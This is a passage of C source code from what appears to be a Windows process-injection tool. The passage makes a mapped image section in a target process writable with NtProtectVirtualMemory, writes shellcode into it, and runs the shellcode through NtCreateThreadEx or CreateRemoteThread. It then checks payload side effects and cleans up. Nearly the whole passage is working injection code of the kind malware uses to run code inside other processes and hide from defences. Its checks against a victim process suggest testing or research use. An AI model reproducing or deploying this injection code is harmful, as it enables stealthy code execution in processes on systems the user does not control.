    status = pProtect(h_proc, &protect_base, &protect_size,
                      PAGE_READWRITE, &original_protect);
    if (!NT_SUCCESS(status)) {
        fprintf(stderr, "[-] NtProtectVirtualMemory(.text -> RW) failed "
                        "(status 0x%08lx)\n", (unsigned long)status);
        goto cleanup;
    }
    rw_set = 1;
    printf("[+] NtProtectVirtualMemory: 0x%llx size=0x%llx -> PAGE_READWRITE "
           "(old=0x%lx)\n",
           (unsigned long long)(uintptr_t)protect_base,
           (unsigned long long)protect_size,
           (unsigned long)original_protect);

    {
        SIZE_T written = 0;
        status = pWrite(h_proc, (PVOID)(uintptr_t)shell_addr,
                        sc, sc_size, &written);
        if (!NT_SUCCESS(status) || written != sc_size) {
            fprintf(stderr, "[-] NtWriteVirtualMemory failed (status 0x%08lx, "
                            "wrote %lu/%lu)\n",
                    (unsigned long)status, (unsigned long)written,
                    (unsigned long)sc_size);
            goto cleanup;
        }
        printf("[+] NtWriteVirtualMemory: wrote %lu bytes into mapped %s @ 0x%llx\n",
               (unsigned long)written, pe.text_name,
               (unsigned long long)shell_addr);
    }

    {
        ULONG ignored_old = 0;
        status = pProtect(h_proc, &protect_base, &protect_size,
                          original_protect, &ignored_old);
        if (!NT_SUCCESS(status)) {
            fprintf(stderr, "[-] NtProtectVirtualMemory(restore 0x%lx) failed "
                            "(status 0x%08lx)\n",
                    (unsigned long)original_protect, (unsigned long)status);
            goto cleanup;
        }
        rw_set = 0;
        printf("[+] NtProtectVirtualMemory: restored protection 0x%lx\n",
               (unsigned long)original_protect);
    }
    FlushInstructionCache(h_proc, (LPCVOID)(uintptr_t)shell_addr, sc_size);

    {
        BYTE *check = (BYTE *)malloc(sc_size);
        if (!check) {
            fprintf(stderr, "[-] out of memory for shellcode verification\n");
            goto cleanup;
        }
        if (!read_remote(h_proc, shell_addr, check, sc_size) ||
            memcmp(check, sc, sc_size) != 0) {
            free(check);
            fprintf(stderr, "[-] mapped image shellcode read-back verification failed\n");
            goto cleanup;
        }
        free(check);
        printf("[+] shellcode read-back verified in mapped image view\n");
    }

    /* 6. Execute from the image-backed mapped view. */
    if (pCreateThreadEx) {
        status = pCreateThreadEx(&h_thread, THREAD_ALL_ACCESS, NULL, h_proc,
                                 (PVOID)(uintptr_t)shell_addr, NULL,
                                 0, 0, 0, 0, NULL);
        if (!NT_SUCCESS(status) || !h_thread) {
            fprintf(stderr, "[-] NtCreateThreadEx failed (status 0x%08lx); "
                            "falling back to CreateRemoteThread\n",
                    (unsigned long)status);
            if (h_thread) {
                CloseHandle(h_thread);
                h_thread = NULL;
            }
        } else {
            tid = GetThreadId(h_thread);
            printf("[+] NtCreateThreadEx: tid=%lu start=0x%llx (image-backed view)\n",
                   (unsigned long)tid, (unsigned long long)shell_addr);
        }
    }
    if (!h_thread) {
        h_thread = CreateRemoteThread(h_proc, NULL, 0,
                                      (LPTHREAD_START_ROUTINE)(uintptr_t)shell_addr,
                                      NULL, 0, &tid);
        if (!h_thread) {
            fprintf(stderr, "[-] CreateRemoteThread failed (error %lu)\n", GetLastError());
            goto cleanup;
        }
        printf("[+] CreateRemoteThread: tid=%lu start=0x%llx (image-backed view)\n",
               (unsigned long)tid, (unsigned long long)shell_addr);
    }
    thread_running = 1;

    /* 7. Wait for the remote thread. */
    wait_res = WaitForSingleObject(h_thread, timeout_ms);
    if (wait_res == WAIT_TIMEOUT) {
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            thread_running = 0;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited while thread was pending, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            fprintf(stderr, "[-] remote thread did not finish within %lu ms; "
                            "leaving mapped image view at 0x%llx in place "
                            "(thread may still be executing)\n",
                    (unsigned long)timeout_ms,
                    (unsigned long long)(uintptr_t)remote_view);
            leave_mapped = 1;
            goto cleanup;
        }
    } else if (wait_res != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] WaitForSingleObject(remote thread) failed "
                        "(result %lu, error %lu); leaving mapped image view in place\n",
                (unsigned long)wait_res, GetLastError());
        leave_mapped = 1;
        goto cleanup;
    } else {
        thread_running = 0;
        if (GetExitCodeThread(h_thread, &thread_code)) {
            printf("[+] remote thread finished, exit code=0x%lx (%lu)\n",
                   (unsigned long)thread_code, (unsigned long)thread_code);
        }
        if (WaitForSingleObject(h_proc, 200) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target process still running\n");
        }
    }

    /* 8. Unmap the remote image view while the target is alive, before
     * verifying side effects and checking target stability. */
    if (!process_exited && view_active && remote_view) {
        status = pUnmapView(h_proc, remote_view);
        if (!NT_SUCCESS(status)) {
            fprintf(stderr, "[-] remote NtUnmapViewOfSection(0x%llx) failed "
                            "(status 0x%08lx)\n",
                    (unsigned long long)(uintptr_t)remote_view,
                    (unsigned long)status);
            goto cleanup;
        }
        printf("[+] remote NtUnmapViewOfSection: 0x%llx (mapped image view removed)\n",
               (unsigned long long)(uintptr_t)remote_view);
        view_active = 0;
        remote_view = NULL;
    } else if (process_exited) {
        printf("[*] target exited before remote view could be unmapped\n");
        view_active = 0;
    }

    /* 9. Verify embedded payload side effects where observable. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR path[MAX_PATH + 64];
        DWORD n;
        if (process_exited) {
            fprintf(stderr, "[-] target exited unexpectedly during create_temp_file "
                            "payload (exit code=%lu)\n",
                    (unsigned long)process_code);
            goto cleanup;
        }
        n = GetTempPathW(MAX_PATH, temp_dir);
        if (n > 0 && n < MAX_PATH) {
            swprintf(path, sizeof(path) / sizeof(path[0]),
                     L"%ls%lu.txt", temp_dir, (unsigned long)target_pid);
            if (GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
                wprintf(L"[+] verified temp file created: %ls\n", path);
            } else {
                fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                        (unsigned long)target_pid);
                goto cleanup;
            }
        }
    } else if (result_check && strcmp(result_check, "exit_error") == 0) {
        if (!process_exited) {
            if (WaitForSingleObject(h_proc, timeout_ms) == WAIT_OBJECT_0) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
            }
        }
        if (!process_exited || process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %s%lu\n",
                    process_exited ? "" : "still running (",
                    (unsigned long)process_code);
            if (!process_exited) {
                fprintf(stderr, ")\n");
            }
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode with exit code 42\n");
    } else {
        if (process_exited) {
            if (result_check != NULL) {
                fprintf(stderr, "[-] target exited unexpectedly during %s payload "
                                "(exit code=%lu)\n",
                        result_check, (unsigned long)process_code);
                goto cleanup;
            }
            printf("[+] custom shellcode caused target exit (exit code=%lu)\n",
                   (unsigned long)process_code);
        } else if (result_check == NULL) {
            printf("[+] custom shellcode thread completed and target is alive\n");
        } else {
            printf("[+] payload thread completed and target is alive\n");
        }
    }

    /* 10. Check target stability after unmapping the image view. */
    if (!process_exited) {
        Sleep(SETTLE_MS);
        if (WaitForSingleObject(h_proc, 100) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            fprintf(stderr, "[-] target exited unexpectedly during stability check, "
                            "exit code=%lu\n", (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] target process still running and stable after view cleanup\n");
    }

    rc = 0;

cleanup:
    if (rw_set && h_proc && protect_base) {
        ULONG ignored_old = 0;
        if (NT_SUCCESS(pProtect(h_proc, &protect_base, &protect_size,
                                original_protect, &ignored_old))) {
            rw_set = 0;
        } else {
            fprintf(stderr, "[-] cleanup could not restore mapped .text protection\n");
        }
    }
    if (view_active && h_proc && remote_view && !process_exited &&
        !thread_running && !leave_mapped) {
        status = pUnmapView(h_proc, remote_view);
        if (NT_SUCCESS(status)) {
            printf("[+] remote NtUnmapViewOfSection (cleanup): 0x%llx\n",
                   (unsigned long long)(uintptr_t)remote_view);
            view_active = 0;
        } else {
            fprintf(stderr, "[-] cleanup remote NtUnmapViewOfSection failed "
                            "(status 0x%08lx)\n", (unsigned long)status);
        }
    }
    if (leave_mapped && view_active && !process_exited) {
        printf("[*] leaving mapped image view at 0x%llx in live target\n",
               (unsigned long long)(uintptr_t)remote_view);
    }

    printf("[+] cleanup: closing thread/section/file/process handles\n");
    if (h_thread) CloseHandle(h_thread);
    if (h_section) CloseHandle(h_section);
    if (h_file != INVALID_HANDLE_VALUE) CloseHandle(h_file);
    if (h_proc) CloseHandle(h_proc);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (sc_owned) {
        free((void *)sc);
    }
    if (host_dll_owned) {
        free((void *)host_dll);
    }

    return rc;
}
